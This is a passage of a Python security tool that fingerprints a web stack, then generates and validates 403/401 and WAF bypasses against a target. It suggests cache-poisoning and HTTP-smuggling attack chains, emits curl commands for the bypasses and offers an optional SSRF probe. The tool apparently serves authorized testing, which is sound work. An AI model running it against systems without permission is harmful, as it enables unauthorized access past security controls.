        """
        Suggest attack chains by combining multiple bypasses.
        Example: Cache poisoning + Host header injection = Full bypass
        """
        chains = []

        # Look for complementary bypass types
        cache_bypasses = [b for b in self.bypasses if 'Cache' in b.get('type', '')]
        header_bypasses = [b for b in self.bypasses if 'Header' in b.get('type', '')]
        smuggling_bypasses = [b for b in self.bypasses if 'Smuggling' in b.get('type', '')]

        # Chain 1: Cache + Header = Cache Poisoning Attack
        if cache_bypasses and header_bypasses:
            chains.append({
                'name': 'Cache Poisoning via Header Injection',
                'severity': 'CRITICAL',
                'steps': [
                    cache_bypasses[0],
                    header_bypasses[0]
                ],
                'description': 'Combine cache key confusion with header injection to poison cache for all users',
                'cvss_score': 9.5
            })

        # Chain 2: Smuggling + Any bypass = Escalated Attack
        if smuggling_bypasses and len(self.bypasses) > len(smuggling_bypasses):
            other_bypass = [b for b in self.bypasses if b not in smuggling_bypasses][0]
            chains.append({
                'name': 'HTTP Smuggling with Secondary Bypass',
                'severity': 'CRITICAL',
                'steps': [
                    smuggling_bypasses[0],
                    other_bypass
                ],
                'description': 'Use HTTP smuggling to bypass WAF, then exploit secondary vulnerability',
                'cvss_score': 9.8
            })

        # Chain 3: Multiple encoding confusions
        encoding_bypasses = [b for b in self.bypasses if 'Encoding' in b.get('type', '') or 'Unicode' in b.get('type', '')]
        if len(encoding_bypasses) >= 2:
            chains.append({
                'name': 'Layered Encoding Confusion',
                'severity': 'HIGH',
                'steps': encoding_bypasses[:2],
                'description': 'Stack multiple encoding techniques to bypass normalization',
                'cvss_score': 8.0
            })

        return chains


_SOFT_BLOCK_PATTERNS = [
    'just a moment',
    'please verify you are human',
    'checking your browser',
    'ddos protection by',
    'enable javascript and cookies',
    'ray id',
    'cf-mitigated',
    'captcha',
    'are you a robot',
    'access denied',
    'security check',
    'attention required',
    'please wait',
    'bot protection',
]


def _response_matches_homepage(body: bytes, fingerprint: Optional[Dict]) -> bool:
    """True when a response body matches the site homepage/catch-all fingerprint.

    Shared false-positive guard. Any one match is sufficient:
      1. Exact body MD5.
      2. Whitespace-normalised body MD5.
      3. Content-length within 2 % (dynamic pages embedding a timestamp/nonce).

    On SPA apps the homepage == the catch-all (unknown routes serve index.html
    with 200), so this also rejects encoded paths that never reach the protected
    resource — the core A2 bypass false positive.
    """
    if not fingerprint:
        return False
    # Non-security hash: cheap content-identity fingerprint for response diffing.
    if hashlib.md5(body, usedforsecurity=False).hexdigest() == fingerprint['body_hash']:
        return True
    stripped_hash = hashlib.md5(re.sub(rb'\s+', b' ', body),
                                usedforsecurity=False).hexdigest()
    if stripped_hash == fingerprint['body_hash_stripped']:
        return True
    hp_len = fingerprint['content_length']
    if hp_len > 0 and abs(len(body) - hp_len) / hp_len <= 0.02:
        return True
    return False


class BypassValidator:
    """
    Validates generated bypasses to confirm they work.
    """

    # Un bypass di un 403/401 CONFERMA solo se RECUPERA la risorsa protetta:
    # un 2xx che porta contenuto (200/203/206). 201/202/204/205 sono
    # creazione/accettazione/no-content → un'ALTRA azione, non il recupero della
    # risorsa negata (es. POST /api/users → 201 = registrazione, non bypass).
    _RESOURCE_CODES = frozenset({200, 203, 206})

    def __init__(self, bypasses: List[Dict], session: requests.Session,
                 homepage_fingerprint: Optional[Dict] = None):
        self.bypasses = bypasses
        self.session = session
        self.validated = []
        # Fingerprint della homepage/catch-all per scartare i falsi 2xx (SPA
        # serve index.html per rotte ignote). Iniettato dal chiamante (recon).
        self._homepage_fingerprint = homepage_fingerprint
        # Iniettati opzionalmente dal chiamante per logging nel DB
        self.learning_db = None
        self.scan_id = None

    def _response_confirms_bypass(self, response) -> bool:
        """Un vero bypass d'accesso RECUPERA la risorsa protetta: 2xx con
        contenuto (_RESOURCE_CODES), non un soft-block WAF, non la
        homepage/catch-all, non un body vuoto. 201/204/preflight NON confermano."""
        if response.status_code not in self._RESOURCE_CODES:
            return False
        if self._is_soft_blocked(response):
            return False
        body = response.content
        if not body:
            return False
        if _response_matches_homepage(body, self._homepage_fingerprint):
            return False
        return True
    
    def validate_all(self):
        """Validate all generated bypasses"""
        print("\n🧪 Phase 5: Bypass Validation")
        print("=" * 70)
        
        if not self.bypasses:
            print("  ⚠️ No bypasses to validate")
            return []
        
        print(f"  🔬 Validating {len(self.bypasses)} bypass techniques...")
        
        for bypass in self.bypasses:
            if self._validate_bypass(bypass):
                self.validated.append(bypass)
                print(f"    ✅ Validated: {bypass['type']} - {bypass['description']}")
            else:
                print(f"    ❌ Failed: {bypass['type']}")
        
        print(f"\n  📊 Validation complete: {len(self.validated)}/{len(self.bypasses)} bypasses confirmed")
        return self.validated
    
    @staticmethod
    def _is_soft_blocked(response) -> bool:
        """
        Rileva soft-block WAF: risposta 200 con body challenge (Cloudflare JS,
        CAPTCHA, redirect /cdn-cgi/challenge, ecc.).
        Questi falsi 2xx vanno filtrati prima della conferma bypass.
        """
        # Controlla header Location per redirect challenge (allow_redirects=False)
        location = response.headers.get('Location', '')
        if '/cdn-cgi/challenge' in location or '/cdn-cgi/l/chk_jschl' in location:
            return True
        # Controlla header Cloudflare mitigation
        if response.headers.get('cf-mitigated', '').lower() == 'challenge':
            return True
        # Controlla body per pattern challenge
        try:
            body_lower = response.text[:4000].lower()
        except Exception:
            return False
        return any(pattern in body_lower for pattern in _SOFT_BLOCK_PATTERNS)

    def _validate_bypass(self, bypass: Dict) -> bool:
        """Validate a single bypass con N=3 run e soft-block detection.

        Un bypass è confermato solo se ≥ 2 run su 3 restituiscono 2xx
        E non presentano soft-block (challenge WAF mimetizzato come 200).
        Delay randomizzato tra run per ridurre hit su cache deterministico.
        """
        n_runs = 3
        run_results = []
        confirmed_runs = 0

        # Path Normalization bypasses usano redirect (es. /../ → 301 → parent/):
        # allow_redirects=True per catturare il 200 finale invece del 301 intermedio.
        follow_redirects = bypass.get('type') == 'Path Normalization'

        for run_idx in range(1, n_runs + 1):
            # Delay randomizzato inter-run (primo run senza delay)
            if run_idx > 1:
                time.sleep(random.uniform(0.5, 2.0))
            try:
                response = self.session.request(
                    method=bypass['method'],
                    url=bypass['url'],
                    headers=bypass.get('headers', {}),
                    timeout=10,
                    allow_redirects=follow_redirects
                )
                sc = response.status_code
                soft_blocked = self._is_soft_blocked(response)
                # CONFERMA solo se la risorsa protetta è stata RECUPERATA:
                # 2xx con contenuto, non soft-block, non homepage/catch-all
                # (A1: 201/204 esclusi; A2: catch-all SPA escluso).
                run_ok = self._response_confirms_bypass(response)

                # Log soft-block nel DB se rilevato
                if soft_blocked and self.learning_db and self.scan_id:
                    self.learning_db.record_evidence_weight(
                        scan_id=self.scan_id,
                        evidence_type='soft_block.detected',
                        tool='traceroute',
                        lr=0.0,
                        true_positive=False
                    )

                run_results.append({
                    'run': run_idx,
                    'status': sc,
                    'soft_blocked': soft_blocked,
                    'confirmed': run_ok
                })
                if run_ok:
                    confirmed_runs += 1

            except Exception as e:
                run_results.append({
                    'run': run_idx,
                    'status': 0,
                    'soft_blocked': False,
                    'confirmed': False,
                    'error': str(e)
                })

        success_rate = confirmed_runs / n_runs

        if confirmed_runs >= 2:
            bypass['validation'] = {
                'status': 'CONFIRMED',
                'response_code': next(
                    (r['status'] for r in run_results if r.get('confirmed')), 200
                ),
                'run_results': run_results,
                'success_rate': success_rate,
                'validated_at': datetime.now().isoformat()
            }
            return True

        # Almeno un run con status insolito (non blocco standard) → DISCREPANCY
        unusual = any(
            r['status'] not in {0, 400, 401, 403, 421, 429, 503}
            and r['status'] != 0
            for r in run_results
        )
        if unusual:
            best_code = next(
                (r['status'] for r in run_results
                 if r['status'] not in {0, 400, 401, 403, 421, 429, 503}),
                run_results[0]['status']
            )
            bypass['validation'] = {
                'status': 'DISCREPANCY',
                'response_code': best_code,
                'run_results': run_results,
                'success_rate': success_rate,
                'validated_at': datetime.now().isoformat(),
                'note': f'Response differs but not confirmed bypass (success_rate={success_rate:.0%})'
            }

        return False


class ReportGenerator:
    """
    Generates comprehensive reports and exports.
    """
    
    def __init__(self, target_url: str, stack_analyzer: ProgressiveStackAnalyzer, 
                 discrepancies: List[Dict], bypasses: List[Dict]):
        self.target_url = target_url
        self.stack_analyzer = stack_analyzer
        self.discrepancies = discrepancies
        self.bypasses = bypasses
    
    def generate_text_report(self) -> str:
        """Generate human-readable text report"""
        report = f"""
{'=' * 80}
APPLICATION STACK TRACEROUTE v{__version__} - INTELLIGENT RECONSTRUCTION
{'=' * 80}

🎯 TARGET: {self.target_url}
📅 SCAN TIME: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}

{'=' * 80}
📊 DISCOVERED STACK ARCHITECTURE
{'=' * 80}

"""
        
        # Stack layers
        if self.stack_analyzer.stack['layers']:
            report += "🔗 Processing Chain:\n\n"
            for idx, layer in enumerate(self.stack_analyzer.stack['layers'], 1):
                report += f"  {idx}. {layer['type']}: {layer['component']}\n"
                report += f"     Confidence: {layer['confidence']}/100 ({layer['level']})\n"
                report += f"     Evidence: {', '.join(layer['evidence'])}\n\n"
        else:
            report += "  ⚠️ No stack components detected\n\n"
        
        # Discrepancies
        report += f"\n{'=' * 80}\n"
        report += f"🧪 PARSER DISCREPANCIES FOUND: {len(self.discrepancies)}\n"
        report += f"{'=' * 80}\n\n"
        
        if self.discrepancies:
            for idx, disc in enumerate(self.discrepancies, 1):
                report += f"  {idx}. {disc['type']} - {disc.get('test_name', disc.get('method', 'N/A'))}\n"
                severity = disc.get('severity', 'MEDIUM')
                cvss = disc.get('cvss_score', 'N/A')
                report += f"     Severity: {severity} (CVSS: {cvss})\n"
                report += f"     Response: {disc.get('response_code', 'N/A')}\n\n"
        else:
            report += "  ✅ No discrepancies found - stack is consistent\n\n"

        # Bypasses — break down by validation status so DISCREPANCY and
        # UNCONFIRMED candidates are visible, not just CONFIRMED ones (R3).
        def _status(b):
            return b.get('validation', {}).get('status', 'UNCONFIRMED')
        n_confirmed = sum(1 for b in self.bypasses if _status(b) == 'CONFIRMED')
        n_discrepancy = sum(1 for b in self.bypasses if _status(b) == 'DISCREPANCY')
        n_unconfirmed = len(self.bypasses) - n_confirmed - n_discrepancy

        report += f"\n{'=' * 80}\n"
        report += f"🛠️ GENERATED BYPASSES: {len(self.bypasses)}\n"
        report += (f"   CONFIRMED: {n_confirmed}, DISCREPANCY: {n_discrepancy}, "
                   f"UNCONFIRMED: {n_unconfirmed}\n")
        report += f"{'=' * 80}\n\n"

        if self.bypasses:
            for idx, bypass in enumerate(self.bypasses, 1):
                report += f"  {idx}. {bypass['type']}\n"
                report += f"     ID: {bypass['id']}\n"
                report += f"     Status: {_status(bypass)}\n"
                severity = bypass.get('severity', 'MEDIUM')
                report += f"     Severity: {severity}\n"
                report += f"     Description: {bypass['description']}\n"
                report += f"     Command: {bypass['curl_command']}\n"

                ct = bypass.get('causal_trace')
                if ct:
                    report += f"     Layer aggirato: {ct.get('layer_bypassed', 'N/A')}\n"
                    if ct.get('primary_evidence'):
                        report += f"     Evidenza: {ct['primary_evidence']}\n"
                    if ct.get('bayesian_probability') is not None:
                        report += f"     Probabilità bayesiana: {ct['bayesian_probability']:.1%}\n"

                if 'validation' in bypass:
                    status = bypass['validation']['status']
                    report += f"     Validation: {status}\n"

                report += "\n"
        else:
            report += "  ⚠️ No bypasses generated\n\n"
        
        report += f"\n{'=' * 80}\n"
        report += "📝 NOTES:\n"
        report += f"{'=' * 80}\n\n"
        report += "This report contains validated bypass techniques for authorized security testing.\n"
        report += "Use responsibly and only on targets you have permission to test.\n"
        report += "Export JSON for automation with Exploit Orchestrator tools.\n\n"
        
        return report
    
    def export_json(self, filename: Optional[str] = None) -> str:
        """
        Export data to JSON for orchestration tools.
        FORMAT COMPATIBLE with v2.8 - Works with Burp Suite and smart_crawler

        Saves to organized directory structure:
        results/{domain}_{timestamp}/bypasses_{domain}_{timestamp}.json
        """
        # Reuse the directory created at init time (shared with debug log).
        # Fall back to creating a new one only if called standalone.
        domain = urlparse(self.target_url).netloc.replace(':', '_').replace('.', '_')
        if hasattr(self, 'results_dir') and os.path.isdir(self.results_dir):
            output_dir = self.results_dir
            timestamp = self._scan_ts
        else:
            timestamp = int(time.time())
            ensure_results_base()
            output_dir = os.path.join(RESULTS_BASE_STR, f"{domain}_{timestamp}")
            os.makedirs(output_dir, exist_ok=True)

        # Generate filename if not provided
        if not filename:
            filename = f"bypasses_{domain}_{timestamp}.json"

        # Full path to output file
        output_path = os.path.join(output_dir, filename)

        # Extract layer names for infrastructure_chain (v2.8 format)
        infrastructure_chain = []
        for layer in self.stack_analyzer.stack['layers']:
            infrastructure_chain.append(f"{layer['type']}-{layer['component']}")

        # Prepare bypass data (v2.8 format with curl commands)
        export_data = {
            'target_url': self.target_url,
            'scan_timestamp': datetime.now().isoformat(),
            'infrastructure_chain': infrastructure_chain,
            'total_discrepancies': len(self.discrepancies),
            'total_bypasses': len(self.bypasses),
            'bypasses': []
        }

        for idx, bypass in enumerate(self.bypasses, 1):
            bypass_entry = {
                'id': f"bypass_{idx}",
                'type': bypass.get('type', 'Unknown'),
                'target': bypass.get('url', self.target_url),
                'description': bypass.get('description', ''),
                'validated': bypass.get('validation', {}).get('status') == 'CONFIRMED',
                'curl_data': bypass.get('curl_data', {}),
                'payload': str(bypass.get('payload', '')),
                'method': bypass.get('method', 'GET'),
            }

            # Preserva il curl_command già calcolato dai generator (_generate_method_bypass,
            # _generate_path_bypass, ecc.) che includono il metodo HTTP corretto.
            # Ricalcola solo se assente (backward compat con bypass da engine esterno).
            existing_curl = bypass.get('curl_command', '')
            if existing_curl and not existing_curl.startswith('curl -i \'\''):
                bypass_entry['curl_command'] = existing_curl
            else:
                bypass_entry['curl_command'] = self._generate_curl_command(bypass_entry)

            export_data['bypasses'].append(bypass_entry)

        # Save to JSON file in organized directory
        with open(output_path, 'w') as f:
            json.dump(export_data, f, indent=2, default=str)

        # Issue #102: output consolidation — the legacy block printed the
        # output directory three times (JSON Export + Output directory +
        # Text Report). Now just stash the stats on the instance; the main
        # orchestrator prints a single consolidated Output block before
        # ANALYSIS COMPLETE.
        self._last_export_stats = {
            'json_path': output_path,
            'total_bypasses': len(export_data['bypasses']),
            'validated_bypasses': len(
                [b for b in export_data['bypasses'] if b['validated']]
            ),
        }

        return output_path

    def _generate_curl_command(self, bypass_entry: Dict) -> str:
        """Generate curl command for a specific bypass (v2.8 format)"""
        base_url = self.target_url
        curl_data = bypass_entry.get('curl_data', {})

        if not curl_data:
            # Fallback: usa il method dal bypass_entry se disponibile
            method = bypass_entry.get('method', 'GET')
            url = bypass_entry.get('target', base_url)
            if method and method != 'GET':
                return f"curl -i -X {method} '{url}'"
            return f"curl -i '{url}'"

        method = curl_data.get('method', 'GET')

        # Build curl command
        cmd_parts = ['curl', '-i']

        # Add method
        if method != 'GET':
            cmd_parts.append(f'-X {method}')

        # Add headers
        headers = curl_data.get('headers', {})
        for header, value in headers.items():
            if not header.startswith(':'):  # Skip HTTP/2 pseudo-headers
                cmd_parts.append(f'-H "{header}: {value}"')

        # Add data
        if 'data' in curl_data:
            if isinstance(curl_data['data'], str):
                cmd_parts.append(f'-d "{curl_data["data"]}"')
            elif isinstance(curl_data['data'], dict):
                cmd_parts.append(f"-d '{json.dumps(curl_data['data'])}'")

        # Add path/query
        path = curl_data.get('path', '')
        query = curl_data.get('query', '')
        full_url = f"{base_url}{path}{query}"

        cmd_parts.append(f'"{full_url}"')

        # Add notes
        if 'note' in curl_data:
            return f"# Note: {curl_data['note']}\n{' '.join(cmd_parts)}"

        return ' '.join(cmd_parts)


def _normalize_target_url(raw: str) -> str:
    """Normalise and validate a target URL. Fixes a single-slash scheme
    (``https:/host`` -> ``https://host``), adds a missing scheme, and rejects a
    URL with no host with a clear error instead of a later crash."""
    url = (raw or '').strip()
    # Repair a scheme written with 0 or 1 slash (https:host / https:/host) without
    # touching a correct 'https://host'.
    url = re.sub(r'^(https?):/?(?!/)', r'\1://', url, flags=re.IGNORECASE)
    if not re.match(r'^[a-zA-Z][a-zA-Z0-9+.\-]*://', url):
        url = 'https://' + url
    parsed = urlparse(url)
    if not parsed.netloc:
        raise ValueError(f"Invalid target URL: {raw!r} (no host supplied)")
    return url


class ApplicationTraceroute:
    """
    Main orchestrator for the complete analysis workflow.
    """
    
    def __init__(self, target_url: str, forbidden_endpoint: Optional[str] = None,
                 skip_forbidden_tests: bool = False, debug_mode: bool = False,
                 enable_ssrf: bool = False,
                 learning_profile=None, engagement: Optional[str] = None):
        target_url = _normalize_target_url(target_url)
        self.target_url = target_url.rstrip('/')
        self.enable_ssrf = enable_ssrf
        self.forbidden_endpoint = forbidden_endpoint
        self.skip_forbidden_tests = skip_forbidden_tests

        # Create a single results directory shared by JSON export and debug log.
        # Use the same domain slug and timestamp as export_json() so everything
        # lands in one folder regardless of when each piece is written.
        ensure_results_base()
        domain = urlparse(self.target_url).netloc.replace(':', '_').replace('.', '_')
        self._scan_ts = int(time.time())
        self.results_dir = os.path.join(RESULTS_BASE_STR, f"{domain}_{self._scan_ts}")
        os.makedirs(self.results_dir, exist_ok=True)

        # Initialize base session
        base_session = TimeoutSession()
        base_session.verify = False

        # Wrap with DebugSession when --debug is requested
        self.debug_logger = None
        if debug_mode:
            if DEBUG_LOGGER_AVAILABLE:
                self.debug_logger = DebugLogger(output_dir=self.results_dir, enabled=True)
                self.session = DebugSession(base_session, self.debug_logger)
                print(f"  🐛 Debug mode enabled — logging to: {self.debug_logger.output_file}")
            else:
                print("  ⚠  Debug mode requested but debug_logger module not available")
                self.session = base_session
        else:
            self.session = base_session

        # Components
        self.stack_analyzer = ProgressiveStackAnalyzer(target_url)
        self.stack_analyzer.session = self.session  # Share session

        self.forbidden_finder = ForbiddenEndpointFinder(target_url, self.session)
        self.discrepancy_tester = None
        self.bypass_generator = None
        self.bypass_validator = None
        self.report_generator = None

        # SQLite Learning System. learning_profile ('bounty'/'client'/None)
        # tunes _calculate_weight; engagement is a local label kept out of
        # prior keys. See core/learning/profile_config.py for details.
        self.learning_profile = learning_profile
        self.engagement = engagement
        if LEARNING_DB_AVAILABLE:
            self.learning_db = LearningDB(profile=learning_profile)
        else:
            self.learning_db = None
        self.scan_id = None
    
    async def run_full_analysis(self):
        """Run complete analysis workflow"""
        print("\n" + "=" * 80)
        print(f"🔬 APPLICATION STACK TRACEROUTE v{__version__}")
        print("🎯 Intelligent Stack Reconstruction & Bypass Generation")
        print("=" * 80)
        print(f"\n🎯 Target: {self.target_url}\n")

        # Registra scan all'inizio — scan_id usato da tutti i record_* durante lo scan
        if self.learning_db:
            engagement_id = self.learning_db.ensure_engagement(self.engagement)
            self.scan_id = self.learning_db.record_scan(
                tool='traceroute',
                target=self.target_url,
                engagement_id=engagement_id,
            )

        # Phase 0: Find Forbidden Endpoint
        if not self.skip_forbidden_tests:
            self.forbidden_endpoint = self.forbidden_finder.find(self.forbidden_endpoint)
        
        # Phase 1: Send Baseline Request
        print("\n🔍 Phase 1: Baseline Analysis")
        print("=" * 70)
        try:
            baseline_response = self.stack_analyzer.send_baseline_request()
        except requests.exceptions.RequestException as exc:
            print(f"  ❌ Cannot reach the target ({exc.__class__.__name__}): {exc}")
            print("     Check the URL and connectivity — aborting scan cleanly.")
            return "Scan aborted: target unreachable (baseline request failed)."
        print(f"  ✅ Baseline request completed (Status: {baseline_response.status_code})")
        
        # Phase 2: Progressive Stack Fingerprinting
        print("\n🔍 Phase 2: Progressive Stack Fingerprinting")
        print("=" * 70)
        
        # 2a: Header Timeline Analysis
        timeline = self.stack_analyzer.analyze_header_timeline(baseline_response)
        print(f"  ✅ Header timeline analyzed: {len(timeline)} processing hops detected")
        
        # 2b: Deep Fingerprinting
        self.stack_analyzer.progressive_fingerprinting(baseline_response)
        
        # 2c: Correlate Stack
        self.stack_analyzer.correlate_stack()
        
        # Phase 3: Discrepancy Testing
        if self.forbidden_endpoint and not self.skip_forbidden_tests:
            self.discrepancy_tester = DiscrepancyTester(
                self.target_url,
                self.forbidden_endpoint,
                self.session,
                self.stack_analyzer
            )
            self.discrepancy_tester.ssrf_enabled = self.enable_ssrf
            # Inietta LearningDB in DiscrepancyTester e tutti i componenti avanzati
            if self.learning_db and self.scan_id:
                self.discrepancy_tester.inject_learning_db(
                    self.learning_db, self.scan_id
                )
                # TASK 3.2 — inietta learning_db anche in stack_analyzer per z-score timing
                self.stack_analyzer.learning_db = self.learning_db
                self.stack_analyzer.scan_id = self.scan_id
                self.stack_analyzer.target_url = self.target_url
            discrepancies = self.discrepancy_tester.test_all_discrepancies()
        else:
            print("\n⚠️ Phase 3: Skipping discrepancy testing (no forbidden endpoint)")
            discrepancies = []
        
        # Phase 4: Bypass Generation
        self.bypass_generator = BypassGenerator(
            discrepancies,
            self.stack_analyzer.stack,
            self.forbidden_endpoint or ''
        )
        bypasses = self.bypass_generator.generate_all_bypasses()
        
        # Phase 5: Bypass Validation
        # Passa il fingerprint homepage/catch-all del recon al validator così
        # scarta i falsi 2xx (SPA catch-all) — vedi _response_confirms_bypass.
        _hp_fp = getattr(getattr(self, 'discrepancy_tester', None),
                         '_homepage_fingerprint', None)
        self.bypass_validator = BypassValidator(
            bypasses, self.session, homepage_fingerprint=_hp_fp
        )
        validated_bypasses = self.bypass_validator.validate_all()
        # Full list, annotated by the validator with per-bypass validation status
        # (CONFIRMED / DISCREPANCY / none). Passed to the report so DISCREPANCY
        # and unconfirmed candidates stay visible instead of being discarded (R3).
        all_bypasses = self.bypass_validator.bypasses

        # Phase 6: Report Generation
        self.report_generator = ReportGenerator(
            self.target_url,
            self.stack_analyzer,
            discrepancies,
            all_bypasses
        )
        
        # Generate text report
        text_report = self.report_generator.generate_text_report()
        
        # Export JSON (returns full path)
        json_file = self.report_generator.export_json()

        # Save text report in the same directory as JSON
        output_dir = os.path.dirname(json_file)
        domain = urlparse(self.target_url).netloc.replace(':', '_').replace('.', '_')
        timestamp = int(time.time())
        report_filename = f"traceroute_{domain}_{timestamp}.txt"
        report_path = os.path.join(output_dir, report_filename)

        with open(report_path, 'w') as f:
            f.write(text_report)

        # Issue #102: single consolidated Output block instead of three
        # scattered print statements that each named the same directory.
        _export_stats = getattr(self.report_generator, '_last_export_stats', {})
        _json_path = _export_stats.get('json_path', json_file)
        print(f"\n📁 Output: {output_dir}/")
        print(f"   ├── {os.path.basename(_json_path)}  "
              f"({_export_stats.get('total_bypasses', 0)} bypasses, "
              f"{_export_stats.get('validated_bypasses', 0)} validated)")
        print(f"   └── {os.path.basename(report_path)}")

        # Print summary
        print("\n" + "=" * 80)
        print("📊 ANALYSIS COMPLETE")
        print("=" * 80)
        print(f"  Stack Layers: {len(self.stack_analyzer.stack['layers'])}")
        print(f"  Discrepancies: {len(discrepancies)}")
        print(f"  Bypasses Generated: {len(bypasses)}")
        print(f"  Bypasses Validated: {len(validated_bypasses)}")
        print("\n" + "=" * 80)

        # Aggiorna record con dati finali e avvia update_priors in background
        if self.learning_db and self.scan_id:
            stack_sig = _build_stack_signature(self.stack_analyzer.stack.get('layers', []))
            self.learning_db._update_scan_outcome(
                scan_id=self.scan_id,
                stack_signature=stack_sig,
                outcome_summary={'bypasses_found': len(validated_bypasses)}
            )
            # Wait (bounded) for the learning update so it actually persists
            # before the process exits (L1).
            self.learning_db.update_priors_blocking(
                'traceroute', _hash_target(self.target_url)
            )

        return text_report


def main():
    import argparse

    parser = argparse.ArgumentParser(
        description=f'Application Stack Traceroute v{__version__} - Intelligent Stack Reconstruction',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  security-traceroute https://target.com
  security-traceroute https://target.com --forbidden-endpoint https://target.com/admin
  security-traceroute https://target.com --skip-forbidden-tests
        """
    )

    parser.add_argument('--version', action='version', version=f'security-traceroute {__version__}')
    parser.add_argument('target', nargs='?', help='Target URL to analyze')
    parser.add_argument(
        '--forbidden-endpoint',
        help='Known 403/401 endpoint for bypass testing (e.g. https://target.com/admin)'
    )
    parser.add_argument(
        '--skip-forbidden-tests',
        action='store_true',
        help='Skip tests requiring forbidden endpoint'
    )
    parser.add_argument(
        '--debug',
        action='store_true',
        help='Enable debug mode: log every HTTP request/response to a JSON file in the results directory'
    )
    parser.add_argument(
        '--enable-ssrf',
        action='store_true',
        help='Enable the out-of-band SSRF test in the attack chain (needs interactsh-client). '
             'Off by default: it fires ~30 requests + an OOB poll on every scan.'
    )
    parser.add_argument(
        '--profile',
        choices=['bounty', 'client'],
        default='bounty',
        help="Learning profile for LearningDB weighting. "
             "'bounty' (default): short memory (half-life ~23d), high "
             "cross-target sharing. 'client': long memory (half-life ~230d), "
             "strict per-target isolation."
    )
    parser.add_argument(
        '--engagement',
        default=None,
        help="Local label for this engagement (e.g. 'acme-2026-q4'). "
             "Shown in logs only. NEVER mixed into prior keys or target "
             "hashes, so switching engagements cannot leak into the DB."
    )

    args = parser.parse_args()

    # Require target for normal operation
    if not args.target:
        parser.error("the following arguments are required: target")

    # Run analysis
    try:
        tracer = ApplicationTraceroute(
            args.target,
            forbidden_endpoint=args.forbidden_endpoint,
            skip_forbidden_tests=args.skip_forbidden_tests,
            debug_mode=args.debug,
            enable_ssrf=args.enable_ssrf,
            learning_profile=getattr(args, 'profile', None),
            engagement=getattr(args, 'engagement', None),
        )
    except ValueError as exc:
        parser.error(str(exc))

    # Use asyncio for async operations
    asyncio.run(tracer.run_full_analysis())

    # Flush debug log if enabled
    if args.debug and tracer.debug_logger:
        debug_file = tracer.debug_logger.save()
        if debug_file:
            print(f"\n🐛 DEBUG LOG saved to: {debug_file}")
            print("   Contains: all HTTP I/O, headers, request/response bodies")
            print("   Attach this file when reporting bugs")


if __name__ == "__main__":
    main()
